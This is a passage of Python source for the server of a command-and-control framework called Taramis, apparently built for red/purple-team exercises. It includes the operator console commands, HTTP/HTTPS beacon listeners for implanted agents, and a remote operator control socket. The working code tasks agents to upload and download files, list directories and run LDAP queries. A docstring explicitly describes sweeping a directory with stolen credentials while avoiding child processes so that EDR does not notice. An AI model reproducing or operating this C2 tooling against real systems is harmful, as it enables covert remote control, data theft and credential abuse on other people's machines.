        print(f"{C.DIM}[job {jid}] {label}{C.RESET}")
        self.do_fg(str(jid))

    def complete_vm(self, text: str, line: str, begidx: int, endidx: int) -> List[str]:
        return [t for t in ("stat", "procs", "globals", "mem", "socks",
                            "cfg", "ffi", "hooks", "all") if t.startswith(text)]

    def do_vm(self, arg: str) -> None:
        """vm [stat|procs|globals|mem|socks|cfg|ffi|hooks|all]

Live introspection of the AGENT'S OWN VM (VM_INTROSPECT hostcall, zero
fork): stack/frames depth, loaded procedures, non-nil globals, managed
memory handles, open sockets, the live config store (C2 profile, policy
flags), resolved FFI symbols, and installed FFI dispatch hooks.
Default section: stat.
Debug a beacon that has been running for days straight from the console."""
        a = self._require_agent()
        if not a:
            return
        what = arg.strip() or "stat"
        bc = _compile_template(self._tpl(a, "vm"), __WHAT__=what)
        jid = a.enqueue_bc(bc, f"vm {what}")
        print(f"{C.DIM}[job {jid}] vm {what}{C.RESET}")
        self.do_fg(str(jid))

    def do_ldap(self, arg: str) -> None:
        """ldap <base> [<filter>] [host=<host:port>] [bind=<dn>] [pass=<pw>]

Free LDAP search from the agent WITHOUT ldapsearch/python-ldap: the agent
talks to the directory through raw libldap FFI (zero fork). Anonymous when
no bind credentials are given; host defaults to 127.0.0.1:389. Filters
may contain spaces if quoted:
  ldap dc=corp,dc=purple
  ldap ou=people,dc=corp "(objectClass=inetOrgPerson)" bind=cn=admin,dc=corp,dc=purple pass=secret
Purple use: sweep the directory with sampled/stolen credentials from a
legit user session - no child process for the EDR to watch."""
        a = self._require_agent()
        if not a:
            return
        if a.platform not in ("linux",):
            print("ldap: linux builtin for now (wldap32 twin pending)")
            return
        try:
            parts = shlex.split(arg)
        except ValueError as e:
            print(f"parse error: {e}")
            return
        base = ""
        filt_tokens: List[str] = []
        host = "127.0.0.1"
        port = "389"
        bind = ""
        pw = ""
        for tok in parts:
            if tok.startswith("host="):
                hv = tok[5:]
                if ":" in hv:
                    host, _, port = hv.rpartition(":")
                else:
                    host = hv
            elif tok.startswith("bind="):
                bind = tok[5:]
            elif tok.startswith("pass="):
                pw = tok[5:]
            elif not base:
                base = tok
            else:
                filt_tokens.append(tok)
        if not base:
            print("usage: ldap <base> [<filter>] [host=<h:port>] [bind=<dn>] [pass=<pw>]")
            return
        bc = _compile_template(self._tpl(a, "ldap"),
                               __HOST__=host, __PORT__=port, __BASE__=base,
                               __FILTER__=" ".join(filt_tokens),
                               __BIND__=bind, __PASS__=pw)
        label = f"ldap {base}" + (f" {' '.join(filt_tokens)}" if filt_tokens else "")
        jid = a.enqueue_bc(bc, label)
        print(f"{C.DIM}[job {jid}] {label}{C.RESET}")
        self.do_fg(str(jid))

    def do_modules(self, arg: str) -> None:
        """modules

List loaded kernel modules (Linux /proc/modules; notice on Windows)."""
        a = self._require_agent()
        if not a:
            return
        bc = _compile_template(self._tpl(a, "modules"))
        jid = a.enqueue_bc(bc, "modules")
        print(f"{C.DIM}[job {jid}] modules{C.RESET}")
        self.do_fg(str(jid))


    def complete_c2(self, text: str, line: str, begidx: int, endidx: int) -> List[str]:
        opts = ["show", "set"]
        if text:
            return [o for o in opts if o.startswith(text)]
        return opts

    def do_fs(self, arg: str) -> None:
        """fs on [root] | fs off

Enable/disable agent filesystem access at runtime via config.set("POLY", "FS", ...).

Notes:
- This changes the agent VM policy from inside the VM.
- If you pass a root, it also sets FS root jail via "FSRT".
"""
        a = self._require_agent()
        if not a:
            return
        parts = shlex.split(arg)
        if not parts or parts[0] not in ("on", "off"):
            print("usage: fs on [root] | fs off")
            return
        mode = parts[0]
        root = parts[1] if len(parts) > 1 else ""
        name = "fs_on" if mode == "on" else "fs_off"
        bc = _compile_template(self._tpl(a, name), __ROOT__=root)
        jid = a.enqueue_bc(bc, f"fs {mode}")
        print(f"{C.DIM}[job {jid}] fs {mode}{C.RESET}")
        self.do_fg(str(jid))

    def do_cd(self, arg: str) -> None:
        """cd <path>

Change directory on the agent."""
        a = self._require_agent()
        if not a:
            return
        path = arg.strip().strip('"')
        if not path:
            print("usage: cd <path>")
            return
        if path.startswith("'") and path.endswith("'") and len(path) >= 2:
            path = path[1:-1]
        bc = _compile_template(self._tpl(a, "cd"), __PATH__=path)
        jid = a.enqueue_bc(bc, f"cd {path}")
        print(f"{C.DIM}[job {jid}] cd {path}{C.RESET}")
        self.do_fg(str(jid))

    def do_ls(self, arg: str) -> None:
        """ls [path]

List a directory on the agent."""
        a = self._require_agent()
        if not a:
            return
        path = arg.strip().strip('"') or "."
        bc = _compile_template(self._tpl(a, "ls"), __PATH__=path)
        jid = a.enqueue_bc(bc, f"ls {path}")
        print(f"{C.DIM}[job {jid}] ls {path}{C.RESET}")
        self.do_fg(str(jid))

    def do_upload(self, arg: str) -> None:
        """upload <local_path> <remote_path>

Upload a local file to the agent."""
        a = self._require_agent()
        if not a:
            return
        try:
            parts = shlex.split(arg)
        except ValueError as e:
            print(f"parse error: {e}")
            return
        if len(parts) != 2:
            print("usage: upload <local_path> <remote_path>")
            return
        local_p = Path(parts[0]).expanduser()
        remote_p = parts[1]
        if not local_p.exists():
            print("local file not found")
            return
        data = local_p.read_bytes()
        bc = _compile_template(
            self._tpl(a, "upload"),
            __REMOTE__=remote_p,
            __DATA_HEX__=data.hex(),
        )
        jid = a.enqueue_bc(bc, f"upload {local_p} -> {remote_p}")
        print(f"{C.DIM}[job {jid}] upload {local_p.name} ({len(data)} bytes) -> {remote_p}{C.RESET}")
        self.do_fg(str(jid))

    def complete_upload(self, text: str, line: str, begidx: int, endidx: int) -> List[str]:
        # complete only the first argument (local path)
        parts = line.split()
        if len(parts) <= 2:
            return _complete_path(text)
        return []

    def do_download(self, arg: str) -> None:
        """download <remote_path> <local_path>

Download a remote file from the agent."""
        a = self._require_agent()
        if not a:
            return
        try:
            parts = shlex.split(arg)
        except ValueError as e:
            print(f"parse error: {e}")
            return
        if len(parts) != 2:
            print("usage: download <remote_path> <local_path>")
            return
        remote_p = parts[0]
        local_p = Path(parts[1]).expanduser()

        # clear any stale payloads
        try:
            while True:
                a.bin_q.get_nowait()
        except queue.Empty:
            pass

        bc = _compile_template(self._tpl(a, "download"), __REMOTE__=remote_p)
        jid = a.enqueue_bc(bc, f"download {remote_p} -> {local_p}")
        print(f"{C.DIM}[job {jid}] download {remote_p} -> {local_p}{C.RESET}")

        # wait for DONE + BINHEX
        t0 = time.time()
        payload: Optional[str] = None
        while True:
            if payload is None:
                try:
                    payload = a.bin_q.get(timeout=0.1)
                except queue.Empty:
                    pass
            if a.is_done(jid) and payload is not None:
                break
            if not self.st.get(a.aid):
                print(f"{C.RED}[agent disconnected during download]{C.RESET}")
                self.cur_agent = None
                return
            if time.time() - t0 > 60.0:
                print(f"{C.RED}(timeout waiting for download){C.RESET}")
                return

        try:
            data = bytes.fromhex(payload)
        except ValueError:
            print("(bad BINHEX payload)")
            return
        local_p.parent.mkdir(parents=True, exist_ok=True)
        local_p.write_bytes(data)
        print(f"saved {len(data)} bytes to {local_p}")

    def complete_download(self, text: str, line: str, begidx: int, endidx: int) -> List[str]:
        # complete only the second argument (local path)
        parts = line.split()
        if len(parts) == 3:
            return _complete_path(text)
        return []


# ===========================================================================
# Control socket: remote operator consoles (server/client split)
# ===========================================================================
#
# The server can be run headless (--headless) and driven remotely over a TCP
# control socket (--ctl PORT). The protocol is line-oriented with the same
# commands as the interactive console, plus a few client-facing verbs:
#
#   <any console command>          run it on a per-connection CLI instance,
#                                  response framed (see below)
#   _pushmod <name> <nbytes>       followed by <nbytes> raw bytes: store them
#                                  in the server's push dir; reply line
#                                  "pushed <server-side path>"
#   _fetchmod <path>                reply "_BIN <nbytes>" + <nbytes> raw bytes;
#                                  <path> must live inside the push dir
#   _pinfo                         reply with the push dir path
#
# Response framing (SMTP DATA style): every response line starting with "."
# is escaped as "..", and the last line of every response is a lone ".".
# so clients can detect the end of a command's output.

_PUSH_DIR: Optional[Path] = None  # set by serve(); files pushed by clients


class _ThreadOut:
    """Per-thread stdout router.

    Installed as sys.stdout so prints from a control-connection thread (and
    its tail thread) go to the right socket, while the local console and
    server messages keep going to the real stdout.
    """

    def __init__(self, default_out):
        self.default = default_out
        self.local = threading.local()

    def install(self, writer) -> None:
        self.local.writer = writer

    def uninstall(self) -> None:
        self.local.writer = None

    def _w(self):
        return getattr(self.local, "writer", None) or self.default

    def write(self, s: str) -> int:
        return self._w().write(s)

    def flush(self) -> None:
        self._w().flush()

    def isatty(self) -> bool:
        try:
            return self._w().isatty()
        except Exception:
            return False

    def fileno(self) -> int:
        return self.default.fileno()


# The global per-thread stdout router (installed as sys.stdout by serve()).
_THREAD_OUT = _ThreadOut(sys.stdout)


class _ConnWriter:
    """File-like object that frames console output onto a control socket."""

    def __init__(self, sock: socket.socket):
        self.sock = sock
        self.buf = ""

    def write(self, s: str) -> int:
        self.buf += s
        while "\n" in self.buf:
            line, self.buf = self.buf.split("\n", 1)
            self.send_line(line)
        return len(s)

    def flush(self) -> None:
        if self.buf:
            line, self.buf = self.buf, ""
            self.send_line(line)

    def send_line(self, line: str) -> None:
        if line.startswith("."):
            line = "." + line
        _sendall(self.sock, (line + "\n").encode("utf-8", "replace"))

    def send_raw(self, data: bytes) -> None:
        _sendall(self.sock, data)

    def terminator(self) -> None:
        _sendall(self.sock, b".\n")


class _SockBuf:
    """Buffered socket reader: lines or exact byte counts."""

    def __init__(self, sock: socket.socket):
        self.sock = sock
        self.buf = b""

    def readline(self) -> Optional[bytes]:
        while b"\n" not in self.buf:
            try:
                chunk = self.sock.recv(65536)
            except OSError:
                return None
            if not chunk:
                return None
            self.buf += chunk
        line, self.buf = self.buf.split(b"\n", 1)
        return line

    def read(self, n: int) -> bytes:
        while len(self.buf) < n:
            try:
                chunk = self.sock.recv(65536)
            except OSError:
                break
            if not chunk:
                break
            self.buf += chunk
        data, self.buf = self.buf[:n], self.buf[n:]
        return data


def _push_dir() -> Path:
    if _PUSH_DIR is None:
        raise RuntimeError("push dir not initialized (server not started)")
    return _PUSH_DIR


def _ctl_push(st: ServerState, rdr: _SockBuf, w: _ConnWriter, arg: str) -> None:
    """Control verb _pushmod: store client-pushed bytes in the push dir."""
    try:
        name, nbytes = arg.split()
        nbytes = int(nbytes)
    except ValueError:
        w.send_line("error: usage: _pushmod <name> <nbytes>")
        w.terminator()
        return
    if nbytes < 0 or nbytes > 64 * 1024 * 1024:
        w.send_line(f"error: bad size {nbytes}")
        w.terminator()
        return
    data = rdr.read(nbytes)
    if len(data) != nbytes:
        w.send_line("error: short read on pushed payload")
        w.terminator()
        return
    safe = Path(name).name  # flattened: no path components accepted
    if not safe or safe in (".", ".."):
        w.send_line(f"error: bad name {name!r}")
        w.terminator()
        return
    dest = _push_dir() / safe
    dest.write_bytes(data)
    w.send_line(f"pushed {dest}")
    w.terminator()


def _ctl_fetch(st: ServerState, rdr: _SockBuf, w: _ConnWriter, arg: str) -> None:
    """Control verb _fetchmod: return a push-dir file as raw bytes."""
    p = Path(arg.strip()).resolve()
    try:
        p.relative_to(_push_dir().resolve())
    except ValueError:
        w.send_line("error: _fetchmod is limited to the server push dir")
        w.terminator()
        return
    if not p.is_file():
        w.send_line(f"error: no such file {arg.strip()}")
        w.terminator()
        return
    data = p.read_bytes()
    w.send_line(f"_BIN {len(data)}")
    w.send_raw(data)
    w.terminator()


def _ctl_client(st: ServerState, sock: socket.socket, addr) -> None:
    """One operator connection on the control socket."""
    sock.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
    print(f"[server] operator console connection from {addr[0]}:{addr[1]}")
    rdr = _SockBuf(sock)
    w = _ConnWriter(sock)
    cli = TaramisCLI(st, interactive=False, writer=w)
    try:
        while True:
            raw = rdr.readline()
            if raw is None:
                break
            line = raw.decode("utf-8", "replace").rstrip("\r")
            verb = line.split()
            if verb and verb[0] == "_pushmod":
                _ctl_push(st, rdr, w, line[len("_pushmod"):].strip())
                continue
            if verb and verb[0] == "_fetchmod":
                _ctl_fetch(st, rdr, w, line[len("_fetchmod"):].strip())
                continue
            if verb and verb[0] == "_pinfo":
                w.send_line(f"pushdir {_push_dir()}")
                w.terminator()
                continue
            try:
                _THREAD_OUT.install(w)
                stop = cli.onecmd(line)
            except Exception as e:  # operator sees it; the server lives on
                print(f"[ctl] internal error: {e!r}")
            finally:
                w.flush()
                _THREAD_OUT.uninstall()
            w.terminator()
            if stop:
                break
    finally:
        cli._stop_tail()
        try:
            sock.close()
        except OSError:
            pass
        print(f"[server] operator console disconnected ({addr[0]}:{addr[1]})")


def start_control_listener(st: ServerState, host: str, port: int) -> None:
    srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    srv.bind((host, port))
    srv.listen(16)

    def accept_loop() -> None:
        while True:
            c, addr = srv.accept()
            threading.Thread(target=_ctl_client, args=(st, c, addr),
                             daemon=True).start()

    threading.Thread(target=accept_loop, daemon=True).start()
    print(f"[server] control socket on {host}:{port} "
          f"(connect with: python3 server/taramis_client.py --port {port})")


class BeaconHandler(BaseHTTPRequestHandler):
    """POST /beacon: one HTTP exchange = one agent poll cycle.

    The request body carries the same line protocol as the TCP transport
    (HELLO/ID/OUT/DONE/POLL); the response body carries the replies
    (NOOP or JOB + bytecode hex). Agents created here are persistent and
    keyed by their beacon identity, so they appear in `agents` like TCP
    sessions.
    """
    server_version = "Taramis"

    def log_message(self, fmt: str, *args) -> None:  # silence per-request spam
        pass

    def do_POST(self) -> None:
        st: "ServerState" = self.server.st  # type: ignore[attr-defined]
        if self.path not in ("/beacon", "/b", "/"):
            self.send_error(404)
            return
        try:
            length = int(self.headers.get("Content-Length", "0"))
        except ValueError:
            length = 0
        body = self.rfile.read(length).decode("utf-8", errors="replace") if length else ""

        # Split keeping the trailing newline on each line.
        lines = body.splitlines(keepends=True)

        # Identify the beacon: the ID line (present on every beacon body
        # from our agent). Unknown/blank id -> anonymous, answered but not
        # attached to a persistent session.
        bid = ""
        for ln in lines:
            if ln.startswith("ID "):
                bid = ln[3:].strip()
                break

        agent = None
        if bid and len(bid) <= 64:
            addr = (self.client_address[0], self.client_address[1])
            transport = getattr(self.server, "transport_label", "http")
            agent = st.beacon_agent(bid, addr, transport)

        resp: List[str] = []
        for ln in lines:
            if agent is not None:
                process_agent_line(st, agent, ln, None, resp)
            elif ln == "POLL\n":
                resp.append("NOOP\n")

        payload = "".join(resp).encode("utf-8")
        self.send_response(200)
        self.send_header("Content-Type", "text/plain")
        self.send_header("Content-Length", str(len(payload)))
        self.send_header("Connection", "close")
        self.end_headers()
        self.wfile.write(payload)
        self.close_connection = True


def start_beacon_listener(st: ServerState, host: str, port: int) -> None:
    """Serve HTTP beacons on `port` (also answers GET / with a plain 200)."""
    class Srv(ThreadingHTTPServer):
        daemon_threads = True
        allow_reuse_address = True

        def __init__(self, addr) -> None:
            super().__init__(addr, BeaconHandler)
            self.st = st

    def serve_get(self) -> None:  # type: ignore[misc]
        try:
            length = int(self.headers.get("Content-Length", "0"))  # type: ignore[attr-defined]
            if length:
                self.rfile.read(length)
        except Exception:
            pass
        payload = b"taramis beacon endpoint\nPOST /beacon with agent line protocol\n"
        self.send_response(200)
        self.send_header("Content-Type", "text/plain")
        self.send_header("Content-Length", str(len(payload)))
        self.send_header("Connection", "close")
        self.end_headers()
        self.wfile.write(payload)
        self.close_connection = True

    BeaconHandler.do_GET = serve_get  # type: ignore[assignment]

    srv = Srv((host, port))
    threading.Thread(target=srv.serve_forever, daemon=True).start()


def _ensure_tls_cert(cert: Optional[str], key: Optional[str]
                     ) -> Tuple[Optional[str], Optional[str]]:
    """Return (cert, key) paths, generating a self-signed pair if missing."""
    if cert and key:
        return cert, key
    if not cert and not key:
        d = Path.home() / ".taramis"
        cert, key = str(d / "tls.pem"), str(d / "tls.key")
        if Path(cert).exists() and Path(key).exists():
            return cert, key
        d.mkdir(parents=True, exist_ok=True)
        print("[server] generating a self-signed TLS certificate "
              f"({cert}; agents must run with --insecure-tls or the lab policy)")
        r = subprocess.run(
            ["openssl", "req", "-x509", "-newkey", "rsa:2048", "-nodes",
             "-days", "3650", "-subj", "/CN=taramis",
             "-keyout", key, "-out", cert],
            capture_output=True)
        if r.returncode != 0:
            print("[server] openssl failed to generate a certificate; "
                  "pass --tls-cert/--tls-key explicitly")
            return None, None
        return cert, key
    print("--tls-cert and --tls-key must be given together")
    return None, None


def start_beacon_listener_tls(st: "ServerState", host: str, port: int,
                              cert: str, key: str) -> bool:
    """Serve the same beacon endpoint as HTTP but wrapped in TLS (HTTPS)."""
    import ssl
    class Srv(ThreadingHTTPServer):
        daemon_threads = True
        allow_reuse_address = True
        transport_label = "https"

        def __init__(self, addr) -> None:
            super().__init__(addr, BeaconHandler)
            self.st = st

    ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
    try:
        ctx.load_cert_chain(cert, key)
    except (OSError, ssl.SSLError) as e:
        print(f"[server] failed to load TLS cert/key: {e}")
        return False
    srv = Srv((host, port))
    srv.socket = ctx.wrap_socket(srv.socket, server_side=True)
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    return True


def serve(host: str, port: int, http_port: Optional[int] = None,
          tls_port: Optional[int] = None,
          tls_cert: Optional[str] = None, tls_key: Optional[str] = None,
          commands: Optional[List[str]] = None, wait_agent: bool = False,
          ctl_port: Optional[int] = None, headless: bool = False) -> None:
    global _PUSH_DIR
    # From here on, sys.stdout is a per-thread router: control-socket threads
    # print to their own connection, everything else to the real stdout.
    if not isinstance(sys.stdout, _ThreadOut):
        _THREAD_OUT.default = sys.stdout
        sys.stdout = _THREAD_OUT
    _PUSH_DIR = Path(tempfile.mkdtemp(prefix="taramis-push-"))

    st = ServerState()

    if http_port:
        start_beacon_listener(st, host, http_port)
        print(f"[server] HTTP beacon listener on {host}:{http_port} "
              f"(POST /beacon)")

    if tls_port:
        cert, key = _ensure_tls_cert(tls_cert, tls_key)
        if cert and key:
            if start_beacon_listener_tls(st, host, tls_port, cert, key):
                print(f"[server] HTTPS beacon listener on {host}:{tls_port} "
                      f"(agent transport 'https')")

    srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    srv.bind((host, port))
    srv.listen(64)

    def accept_loop() -> None:
        while True:
            c, addr = srv.accept()
            c.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
            a = st.add_agent(c, addr)
            t = AgentThread(st, a)
            t.start()

    threading.Thread(target=accept_loop, daemon=True).start()

    if commands:
        cli = TaramisCLI(st)
        if wait_agent:
            print(f"[server] waiting for the first agent ({' / '.join(commands)})")
            t0 = time.time()
            while not st.list_agents():
                if time.time() - t0 > 120.0:
                    print("[server] no agent showed up after 120s; running commands anyway")
                    break
                time.sleep(0.1)
        for cmdline in commands:
            print(f"{C.DIM}[cmd] {cmdline}{C.RESET}")
            cli.onecmd(cmdline)
        return

    if ctl_port:
        start_control_listener(st, host, ctl_port)

    if headless:
        print("[server] headless mode: no local console "
              f"(control socket: {' :' + str(ctl_port) if ctl_port else 'off'})")
        try:
            while True:
                time.sleep(3600.0)
        except KeyboardInterrupt:
            print("[server] shutting down")
        return

    TaramisCLI(st).cmdloop()


if __name__ == "__main__":
    import argparse

    ap = argparse.ArgumentParser()
    ap.add_argument("--host", default="0.0.0.0")
    ap.add_argument("--port", type=int, default=9001)
    ap.add_argument("--http-port", type=int, default=None,
                    help="also serve HTTP beacons (agent transport 'http')")
    ap.add_argument("--tls-port", type=int, default=None,
                    help="also serve HTTPS beacons (agent transport 'https')")
    ap.add_argument("--tls-cert", default=None,
                    help="TLS certificate PEM for --tls-port (self-signed is generated otherwise)")
    ap.add_argument("--tls-key", default=None,
                    help="TLS private key PEM for --tls-port")
    ap.add_argument("-c", "--command", action="append", default=None,
                    help="run this command line after startup (repeatable); no interactive console")
    ap.add_argument("--wait-agent", action="store_true",
                    help="with -c: wait for the first agent to connect before running the commands")
    ap.add_argument("--ctl", type=int, default=None, metavar="PORT",
                    help="also listen for remote operator consoles on this TCP port "
                         "(see server/taramis_client.py)")
    ap.add_argument("--headless", action="store_true",
                    help="do not start the local interactive console (use --ctl to drive the server)")
    args = ap.parse_args()
    serve(args.host, args.port, args.http_port, args.tls_port,
          args.tls_cert, args.tls_key, args.command, args.wait_agent,
          ctl_port=args.ctl, headless=args.headless)
